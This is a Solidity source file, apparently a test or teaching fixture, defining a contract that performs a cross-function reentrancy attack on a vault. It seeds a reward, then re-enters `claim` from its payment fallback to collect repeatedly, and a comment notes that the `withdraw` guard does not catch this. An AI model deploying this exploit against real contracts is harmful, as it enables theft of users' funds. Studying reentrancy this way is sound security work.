// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IVault} from "../interfaces/IVault.sol";

/// @title Cross-function reentrancy attacker.
/// @notice Seeds a reward via `liquidate`, then reenters `claim` from inside
///         its own payout. The `withdraw` guard never fires because only
///         `claim` is being reentered.
contract CrossFunctionAttacker {
    IVault public immutable vault;
    uint256 public immutable maxPulls;
    uint256 public pulls;

    constructor(IVault _vault, uint256 _maxPulls) {
        vault = _vault;
        maxPulls = _maxPulls;
    }

    function deposit(uint256 amount) external {
        vault.deposit{value: amount}();
    }

    function seedReward() external {
        vault.liquidate(address(this));
    }

    function strike() external {
        vault.claim();
    }

    receive() external payable {
        pulls++;
        if (pulls < maxPulls) {
            try vault.claim() {} catch {}
        }
    }
}
